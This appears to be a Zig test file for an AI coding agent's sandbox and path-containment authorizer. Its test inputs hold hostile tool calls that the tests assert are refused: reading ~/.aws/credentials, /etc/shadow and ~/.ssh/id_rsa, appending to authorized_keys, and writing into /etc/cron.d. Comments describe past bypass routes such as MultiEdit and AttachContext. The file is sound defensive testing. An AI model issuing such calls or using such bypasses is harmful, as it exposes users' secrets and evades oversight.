    // entry must not reach `(subpath ...)` or `--bind`, because Seatbelt
    // refuses a whole profile it cannot parse and would take every Bash call
    // in the session down with it.
    try testing.expect(sandboxGrantPath("", &buf) == null);
    try testing.expect(sandboxGrantPath("relative/dir", &buf) == null);
    try testing.expect(sandboxGrantPath("/does/not/exist/at/all", &buf) == null);
}

test "sandboxGrantPath grants the path the kernel resolves, not the symlink" {
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const real = try @import("test_helpers.zig").tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(real);

    try tmp.dir.createDirPath(rt.io, "target");
    const target = try std.fs.path.join(testing.allocator, &.{ real, "target" });
    defer testing.allocator.free(target);
    const link = try std.fs.path.join(testing.allocator, &.{ real, "link" });
    defer testing.allocator.free(link);
    std.Io.Dir.cwd().symLink(rt.io, target, link, .{ .is_directory = true }) catch
        return error.SkipZigTest;

    var buf: [std.fs.max_path_bytes]u8 = undefined;
    const granted = sandboxGrantPath(link, &buf) orelse return error.NoGrant;

    // Both backends judge the resolved path -- Seatbelt matches the canonical
    // vnode path and bwrap resolves a bind source -- so granting the symlink's
    // own spelling would match nothing. `--add-dir /tmp/x` on macOS, where
    // `/tmp` is a symlink to `/private/tmp`, is exactly this case, and it is
    // how the file tools (which resolve before they compare) and the Bash jail
    // came to disagree about the same added directory.
    try testing.expectEqualStrings(target, granted);

    // A trailing separator is an ordinary operator spelling (`/add-dir
    // /data/shared/`, `"additionalDirectories": ["/data/shared/"]`) that
    // nothing upstream normalises away, and the in-process authorizer accepts
    // that root for a `Write`. So it has to be granted at the SAME resolved
    // path as the clean spelling, or the byte-identical `Bash` redirect gets
    // no grant and the one documented write set has two answers again.
    const trailing = try std.fmt.allocPrint(testing.allocator, "{s}/", .{target});
    defer testing.allocator.free(trailing);
    var trailing_buf: [std.fs.max_path_bytes]u8 = undefined;
    const trailing_granted = sandboxGrantPath(trailing, &trailing_buf) orelse
        return error.TrailingSeparatorNotGranted;
    try testing.expectEqualStrings(granted, trailing_granted);

    // Several separators, and the symlinked spelling with one, land in the
    // same place: `realpath` resolves what is left after the trim.
    const many = try std.fmt.allocPrint(testing.allocator, "{s}///", .{link});
    defer testing.allocator.free(many);
    const many_granted = sandboxGrantPath(many, &trailing_buf) orelse
        return error.TrailingSeparatorNotGranted;
    try testing.expectEqualStrings(granted, many_granted);

    // The lone root is all separator and must survive the trim: `/` is a
    // legitimate (if extravagant) added directory, and trimming it to the
    // empty string would turn it into a refusal.
    try testing.expect(sandboxGrantPath("/", &trailing_buf) != null);
}

test "an added directory with a trailing separator is one write set, not two" {
    // The in-process authorizer accepts a trailing-slash additional directory
    // for a `Write` (`absolutePathWithin` short-circuits on a cwd that ends in
    // a separator), and nothing upstream normalises the spelling away:
    // `workspace_dirs.load` trims only " \t\r", and
    // `addSessionWorkingDirectory` dupes an absolute entry verbatim. So if the
    // jail refused that spelling, a `Write` into the directory would succeed
    // while the byte-identical `Bash` redirect was refused -- one documented
    // write set with two answers, decided by which tool asked, reachable by a
    // single stray slash.
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const real = try @import("test_helpers.zig").tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(real);
    try tmp.dir.createDirPath(rt.io, "shared");
    const shared = try std.fs.path.join(testing.allocator, &.{ real, "shared" });
    defer testing.allocator.free(shared);
    const with_slash = try std.fmt.allocPrint(testing.allocator, "{s}/", .{shared});
    defer testing.allocator.free(with_slash);

    // The authorizer's answer for the file tools.
    const extra = [_][]const u8{with_slash};
    const args = try std.fmt.allocPrint(testing.allocator, "file_path={s}/note.txt", .{shared});
    defer testing.allocator.free(args);
    const decision = authorizeToolBounds(
        "workspace-write",
        "/some/other/workspace",
        .{ .extra_dirs = &extra },
        "Write",
        args,
        false,
    );
    try testing.expect(decision.allowed);

    // The jail's answer for Bash has to agree, and at the path the kernel
    // resolves so both backends actually match it.
    var buf: [std.fs.max_path_bytes]u8 = undefined;
    const granted = sandboxGrantPath(with_slash, &buf) orelse
        return error.TrailingSeparatorNotGranted;
    var clean_buf: [std.fs.max_path_bytes]u8 = undefined;
    const clean = sandboxGrantPath(shared, &clean_buf) orelse return error.NoGrant;
    try testing.expectEqualStrings(clean, granted);
}

test "path_arg_keys covers every synonym containment relies on" {
    // Guard against a synonym being dropped from the shared constant: the
    // dispatch layer accepts all of these, so all of them must be checked.
    for ([_][]const u8{ "path", "file_path", "notebook_path", "from", "to", "src", "dst" }) |key| {
        var found = false;
        for (path_arg_keys) |k| {
            if (std.mem.eql(u8, k, key)) found = true;
        }
        try testing.expect(found);
    }
}

test "tilde path is expanded to $HOME before containment, not joined onto cwd" {
    if (builtin.os.tag == .windows) return;

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();

    try tmp.dir.createDirPath(rt.io, "home/.ssh");
    try tmp.dir.createDirPath(rt.io, "workspace");

    const home = try @import("test_helpers.zig").tmpDirPath(testing.allocator, &tmp, "home");
    defer testing.allocator.free(home);
    const cwd = try @import("test_helpers.zig").tmpDirPath(testing.allocator, &tmp, "workspace");
    defer testing.allocator.free(cwd);

    try env_mod.setOverride("HOME", home);
    defer env_mod.clearOverrides();

    // Previously `~/.ssh/authorized_keys` looked like a harmless relative
    // path under the workspace while tools/file.zig wrote it to the real
    // $HOME -- an unprompted append into the user's authorized_keys.
    const d = authorizeTool("workspace-write", cwd, "file_write", "path=~/.ssh/authorized_keys;content=ssh-rsa AAAA");
    try testing.expect(!d.allowed);
}

test "tilde path that lands inside the workspace is still allowed" {
    if (builtin.os.tag == .windows) return;

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();

    try tmp.dir.createDirPath(rt.io, "home/project/src");

    const home = try @import("test_helpers.zig").tmpDirPath(testing.allocator, &tmp, "home");
    defer testing.allocator.free(home);
    const cwd = try @import("test_helpers.zig").tmpDirPath(testing.allocator, &tmp, "home/project");
    defer testing.allocator.free(cwd);

    try env_mod.setOverride("HOME", home);
    defer env_mod.clearOverrides();

    // The workspace happens to live under $HOME, so the expanded path is
    // genuinely in-bounds: expansion must not become a blanket ban on `~`.
    const d = authorizeTool("workspace-write", cwd, "file_write", "path=~/project/src/x.zig;content=y");
    try testing.expect(d.allowed);
}

test "absolute path with .. cannot ride the string-prefix fallback out of the workspace" {
    // `/repo/work/../../etc/passwd` literally starts with `/repo/work/`, so
    // the string-prefix fallback in absolutePathWithinRoot used to override
    // the resolver's (correct) refusal. Lexical canonicalization runs first.
    const d = authorizeTool("workspace-write", "/repo/work", "file_write", "path=/repo/work/../../etc/passwd;content=x");
    try testing.expect(!d.allowed);
}

test "absolute path with in-workspace .. is still allowed" {
    const d = authorizeTool("workspace-write", "/repo/work", "file_read", "path=/repo/work/src/../lib/util.zig");
    try testing.expect(d.allowed);
}

test "an in-workspace symlink out of the workspace is blocked when addressed absolutely" {
    if (builtin.os.tag == .windows) return;

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();

    try tmp.dir.createDirPath(rt.io, "workspace");
    try tmp.dir.createDirPath(rt.io, "outside");
    try tmp.dir.symLink(rt.io, "../outside", "workspace/link", .{});

    const cwd = try @import("test_helpers.zig").tmpDirPath(testing.allocator, &tmp, "workspace");
    defer testing.allocator.free(cwd);

    // The relative spelling was already blocked; the absolute one resolved
    // correctly to `outside` and was then waved back in by the string-prefix
    // fallback because it starts with the workspace path.
    const abs_args = try std.fmt.allocPrint(testing.allocator, "path={s}/link/new.txt;content=x", .{cwd});
    defer testing.allocator.free(abs_args);

    const d = authorizeTool("workspace-write", cwd, "file_write", abs_args);
    try testing.expect(!d.allowed);
}

test "a workspace reached through a symlinked root still accepts its own files" {
    if (builtin.os.tag == .windows) return;

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();

    try tmp.dir.createDirPath(rt.io, "workspace/src");
    try tmp.dir.symLink(rt.io, "workspace", "ws_link", .{});

    // cwd is given through the symlink, which is what happens on macOS where
    // /tmp is a symlink to /private/tmp. Dropping the prefix fallback must not
    // start refusing the workspace's own files. Build the path WITHOUT
    // realpath so the symlink survives into the comparison.
    const tmp_root = try @import("test_helpers.zig").tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(tmp_root);
    const link_cwd = try std.fs.path.join(testing.allocator, &.{ tmp_root, "ws_link" });
    defer testing.allocator.free(link_cwd);

    const args = try std.fmt.allocPrint(testing.allocator, "path={s}/src/x.zig;content=y", .{link_cwd});
    defer testing.allocator.free(args);

    const d = authorizeTool("workspace-write", link_cwd, "file_write", args);
    try testing.expect(d.allowed);
}

test "MultiEdit is contained and blocked exactly like Edit" {
    // MultiEdit is the batched form of Edit and reaches the same write path
    // (tool_dispatch.zig handleFileMultiEdit). It was missing from the
    // read-only mutation blocklist, so a read-only sandbox refused `Edit` and
    // then applied the identical change through `MultiEdit`.
    for ([_][]const u8{ "MultiEdit", "multi_edit", "file_multi_edit" }) |name| {
        const escaping = authorizeTool("workspace-write", "/repo/work", name, "file_path=/etc/x;edits=[]");
        try testing.expect(!escaping.allowed);

        const inside = authorizeTool("workspace-write", "/repo/work", name, "file_path=/repo/work/src/x.zig;edits=[]");
        try testing.expect(inside.allowed);

        const read_only = authorizeTool("read-only", "/repo/work", name, "file_path=/repo/work/src/x.zig;edits=[]");
        try testing.expect(!read_only.allowed);
        try testing.expectEqualStrings("read-only sandbox blocks mutations", read_only.reason);
    }
}

test "an unbalanced quote earlier in the args does not hide the path" {
    // A `Write` whose `content` opens a quote it never closes used to swallow
    // the rest of the blob in this module's private scanner, so the
    // `file_path` that followed it was invisible and containment had nothing
    // to check -- while dispatch, which uses arg_parse's recovery rewind,
    // still read it and wrote the file. Both now share one parser.
    const args = "content=he said \"hi;file_path=/etc/cron.d/zz";
    try testing.expectEqualStrings("/etc/cron.d/zz", pathArg(args, "file_path").?);
    try testing.expect(!authorizeTool("workspace-write", "/repo/work", "Write", args).allowed);
}

test "Grep and Glob search roots are contained" {
    // Their `path` argument is a search root: an uncontained Grep is a read of
    // every matching file under it, which is exactly what containment on
    // `Read` exists to prevent.
    try testing.expect(!authorizeTool("workspace-write", "/repo/work", "Grep", "pattern=AWS_SECRET;path=/Users/u/.aws").allowed);
    try testing.expect(!authorizeTool("read-only", "/repo/work", "Grep", "pattern=AWS_SECRET;path=/etc").allowed);
    try testing.expect(!authorizeTool("workspace-write", "/repo/work", "Glob", "pattern=**/*.pem;path=/etc/ssl").allowed);
    // The in-workspace root (and the no-root default, which means cwd) still pass.
    try testing.expect(authorizeTool("workspace-write", "/repo/work", "Grep", "pattern=todo;path=/repo/work/src").allowed);
    try testing.expect(authorizeTool("workspace-write", "/repo/work", "Grep", "pattern=todo").allowed);
}

test "AttachContext/Brief file reads are contained like Read" {
    // AttachContext (aka Brief) is model-facing, its `path` is REQUIRED, and
    // the handler reads that file off disk and returns the bytes as content.
    // It was absent from workspacePathRequired, so containment never saw it:
    // Read(file_path=~/.aws/credentials) was blocked while the byte-identical
    // AttachContext(path=...) read the file. Every registered spelling has to
    // be covered -- matchesToolName is exact.
    for ([_][]const u8{ "AttachContext", "attach_context", "Brief", "brief" }) |name| {
        try testing.expect(!authorizeTool("workspace-write", "/repo/work", name, "path=/Users/u/.aws/credentials").allowed);
        try testing.expect(!authorizeTool("read-only", "/repo/work", name, "path=/etc/shadow").allowed);
        // In-workspace attachments still work: the floor must not over-block.
        try testing.expect(authorizeTool("workspace-write", "/repo/work", name, "path=/repo/work/README.md").allowed);
    }
}

test "LSP's camelCase filePath is contained" {
    // Two defects in one call: LSP was missing from the tool list AND its
    // target key (`filePath`) was missing from path_arg_keys, so adding the
    // tool alone would still not have contained it.
    try testing.expect(!authorizeTool("workspace-write", "/repo/work", "LSP", "operation=documentSymbol,filePath=/Users/u/.ssh/id_rsa").allowed);
    try testing.expect(!authorizeTool("workspace-write", "/repo/work", "lsp", "operation=hover,filePath=/etc/hosts,line=1,character=1").allowed);
    // The snake_case synonym the handler also accepts.
    try testing.expect(!authorizeTool("workspace-write", "/repo/work", "LSP", "operation=documentSymbol,file_path=/etc/hosts").allowed);
    try testing.expect(authorizeTool("workspace-write", "/repo/work", "LSP", "operation=documentSymbol,filePath=/repo/work/src/main.zig").allowed);
}

test "JsonQuery and the worktree tools are contained" {
    // JsonQuery(path=...) reads an arbitrary JSON file and returns selected
    // contents; the worktree tools create/remove a directory at `path`.
    try testing.expect(!authorizeTool("workspace-write", "/repo/work", "JsonQuery", "path=/Users/u/.config/gh/hosts.json,query=.oauth_token").allowed);
    try testing.expect(!authorizeTool("workspace-write", "/repo/work", "json_query", "path=/etc/hosts,query=.a").allowed);
    try testing.expect(!authorizeTool("workspace-write", "/repo/work", "EnterWorktree", "path=/Users/u/.ssh/wt,branch=x").allowed);
    try testing.expect(!authorizeTool("workspace-write", "/repo/work", "ExitWorktree", "path=/Users/u/.ssh,action=remove").allowed);
    // Inline JSON carries no path, so it stays allowed.
    try testing.expect(authorizeTool("workspace-write", "/repo/work", "JsonQuery", "json={\"a\":1},query=.a").allowed);
}

test "path_arg_keys carries the camelCase filePath spelling" {
    var found = false;
    for (path_arg_keys) |k| {
        if (std.mem.eql(u8, k, "filePath")) found = true;
    }
    try testing.expect(found);
}

test "yolo mode allows mkdir outside workspace (the reported bug)" {
    // This is the exact scenario from the bug report: yolo + workspace-write
    // tried to run `mkdir -p /Users/example/Projects/kali/portfolio-zhirayr`
    // while cwd was /Users/example/Documents/zig-code. Sandbox denied it as
    // "outside workspace". Yolo should override.
    const d = authorizeToolYolo(
        "workspace-write",
        "/Users/example/Documents/zig-code",
        "shell",
        "command=mkdir -p /Users/example/Projects/kali/portfolio-zhirayr",
        true,
    );
    try testing.expect(d.allowed);
}

test "containment sees a path whose value forced the length-prefixed form" {
    // Regression: `extractArg` used to be a private copy of the arg scanner
    // that predated the `key#<len>=` encoding. A path containing `,` or `;`
    // forces that form, and the stale copy returned null for it -- so
    // validateWorkspacePaths found NO path to check and allowed the call.
    // Both spellings must resolve to the same bytes.
    const escaping = "/etc/cron.d/a,b";
    const prefixed = "path#15=" ++ escaping ++ ";content=x";
    try testing.expectEqualStrings(escaping, extractArg(prefixed, "path").?);

    // And the plain form still works, so this is not a one-way swap.
    try testing.expectEqualStrings("/tmp/f.txt", extractArg("path=/tmp/f.txt;content=hello", "path").?);
    try testing.expect(extractArg("path=/tmp/f.txt", "missing") == null);

    // The whole point: an out-of-workspace path in the prefixed form is now
    // refused by containment rather than sailing through unseen.
    try testing.expect(!validateWorkspacePaths("/workspace", &.{}, prefixed));
    try testing.expect(validateWorkspacePaths("/workspace", &.{}, "path#18=/workspace/a,b.txt"));
}

// ── Worktree isolation and the bare-allow widening ────────────────────────

test "worktree isolation refuses an edit into the main checkout and allows one inside the worktree" {
    const worktree = "/repo/.claude/worktrees/feature";
    const main_checkout = "/repo";
    const oob = [_][]const u8{main_checkout};
    const bounds: Bounds = .{ .out_of_bounds_dirs = &oob };

    // The documented first check: "Claude Code blocks an Edit, Write, or
    // NotebookEdit that targets a path in the main checkout."
    const refused = authorizeToolBounds("workspace-write", worktree, bounds, "Write", "file_path=/repo/main.txt", false);
    try testing.expect(!refused.allowed);
    try testing.expect(refused.worktree_isolation);

    // The default worktree location is itself under the repository root, so
    // the workspace has to win over the protected root or an isolated
    // session could not edit anything at all.
    const allowed = authorizeToolBounds(
        "workspace-write",
        worktree,
        bounds,
        "Write",
        "file_path=/repo/.claude/worktrees/feature/inside.txt",
        false,
    );
    try testing.expect(allowed.allowed);
}

test "worktree isolation sees a relative path and a traversal out of the worktree" {
    const worktree = "/repo/.claude/worktrees/feature";
    const oob = [_][]const u8{"/repo"};
    const bounds: Bounds = .{ .out_of_bounds_dirs = &oob };

    const traversal = authorizeToolBounds(
        "workspace-write",
        worktree,
        bounds,
        "Edit",
        "file_path=../../../main.txt",
        false,
    );
    try testing.expect(!traversal.allowed);
    try testing.expect(traversal.worktree_isolation);

    const relative_inside = authorizeToolBounds("workspace-write", worktree, bounds, "Edit", "file_path=inside.txt", false);
    try testing.expect(relative_inside.allowed);
}

test "worktree isolation outranks yolo and danger-full-access" {
    const oob = [_][]const u8{"/repo"};
    const bounds: Bounds = .{ .out_of_bounds_dirs = &oob };

    // Isolation is enforcement a `--worktree` session carries, not a
    // permission tier a bypass mode can step over.
    const yolo = authorizeToolBounds("workspace-write", "/wt", bounds, "Write", "file_path=/repo/x", true);
    try testing.expect(!yolo.allowed);
    try testing.expect(yolo.worktree_isolation);

    const full = authorizeToolBounds("danger-full-access", "/wt", bounds, "Write", "file_path=/repo/x", false);
    try testing.expect(!full.allowed);
}

test "worktree isolation covers only the file-edit tools" {
    const oob = [_][]const u8{"/repo"};
    const bounds: Bounds = .{ .out_of_bounds_dirs = &oob };

    for ([_][]const u8{ "Write", "write", "file_write", "Edit", "MultiEdit", "NotebookEdit", "notebook_edit" }) |name| {
        try testing.expect(isolationProtectedTool(name));
    }
    // The command-shaped checks (working directory, git redirects, command
    // shape) are judged from command TEXT by a different gate.
    for ([_][]const u8{ "Bash", "shell", "Read", "Grep", "Glob", "ListDir" }) |name| {
        try testing.expect(!isolationProtectedTool(name));
    }

    // A Read of the main checkout is not one of the four isolation checks.
    // Ordinary workspace containment still has its say (it refuses the path
    // for being outside the worktree), but the refusal must not be the
    // isolation boundary's.
    const read = authorizeToolBounds("workspace-write", "/repo/.claude/worktrees/f", bounds, "Read", "file_path=/repo/main.txt", false);
    try testing.expect(!read.worktree_isolation);

    // And with a bare `Read` allow rule widening containment, the same read
    // goes through: isolation does not stand in its way.
    const widened = authorizeToolBounds(
        "workspace-write",
        "/repo/.claude/worktrees/f",
        .{ .out_of_bounds_dirs = &oob, .tool_unbounded_by_allow_rule = true },
        "Read",
        "file_path=/repo/main.txt",
        false,
    );
    try testing.expect(widened.allowed);
}

test "an empty out-of-bounds set leaves every decision exactly as it was" {
    const with_empty = authorizeToolBounds("workspace-write", "/repo", .{}, "Write", "file_path=/repo/x", false);
    const legacy = authorizeToolYoloDirs("workspace-write", "/repo", &.{}, "Write", "file_path=/repo/x", false);
    try testing.expectEqual(legacy.allowed, with_empty.allowed);
    try testing.expect(!with_empty.worktree_isolation);
}

test "only a bare allow rule widens containment past the working directories" {
    // `Write(*)`: containment still refuses the outside path.
    const narrow = authorizeToolBounds("workspace-write", "/repo", .{}, "Write", "file_path=/elsewhere/outside.txt", false);
    try testing.expect(!narrow.allowed);
    try testing.expectEqualStrings("sandbox blocks paths outside workspace", narrow.reason);

    // Bare `Write`: "To pre-approve paths outside them too, write the bare
    // name of each tool you want."
    const wide = authorizeToolBounds(
        "workspace-write",
        "/repo",
        .{ .tool_unbounded_by_allow_rule = true },
        "Write",
        "file_path=/elsewhere/outside.txt",
        false,
    );
    try testing.expect(wide.allowed);
}

test "the bare-allow widening does not reach past the worktree isolation boundary" {
    const oob = [_][]const u8{"/repo"};
    const decision = authorizeToolBounds(
        "workspace-write",
        "/wt",
        .{ .out_of_bounds_dirs = &oob, .tool_unbounded_by_allow_rule = true },
        "Write",
        "file_path=/repo/main.txt",
        false,
    );
    try testing.expect(!decision.allowed);
    try testing.expect(decision.worktree_isolation);
}

test "bench-r21: isNetworkPath recognises both documented shapes and nothing else" {
    // "on Windows, a UNC path such as `\\server\share\file`, and on macOS
    // and Linux, a `/net` automount path such as `/net/fileserver/notes.txt`".
    // An ordinary local path is not one, and neither is a name that merely
    // starts with the same letters, nor a root with no host after it.
    const path_cases = [_]struct { p: []const u8, want: bool }{
        .{ .p = "/net/fileserver/notes.txt", .want = true },
        .{ .p = "/net", .want = true },
        .{ .p = "//fileserver/share/file", .want = true },
        .{ .p = "\\\\fileserver\\share\\file", .want = true },
        .{ .p = "\\net\\fileserver\\notes.txt", .want = true },
        .{ .p = "/network/notes.txt", .want = false },
        .{ .p = "/nets/notes.txt", .want = false },
        .{ .p = "/Users/u/notes.txt", .want = false },
        .{ .p = "notes.txt", .want = false },
        .{ .p = "///", .want = false },
        .{ .p = "", .want = false },
    };
    for (path_cases) |c| {
        try testing.expectEqual(c.want, isNetworkPath(c.p));
    }

    // Read through the one `path_arg_keys`/`extractArg` pair containment
    // itself reads, so the two see a call's path under exactly the same
    // spellings -- including the quoted form and the synonyms.
    const call_cases = [_]struct { args: []const u8, want: bool }{
        .{ .args = "file_path=/net/fs/notes.txt", .want = true },
        .{ .args = "path=/net/fs", .want = true },
        .{ .args = "notebook_path=\"//fs/share/nb.ipynb\"", .want = true },
        .{ .args = "content=x;file_path=/net/fs/notes.txt", .want = true },
        .{ .args = "file_path=/repo/notes.txt", .want = false },
        .{ .args = "file_path=/network/notes.txt", .want = false },
        // Not a path argument at all: a command that merely mentions one is
        // the Bash gate's business, not containment's.
        .{ .args = "command=ls /net/fs", .want = false },
    };
    for (call_cases) |c| {
        try testing.expectEqual(c.want, callNamesNetworkPath(c.args));
    }
}
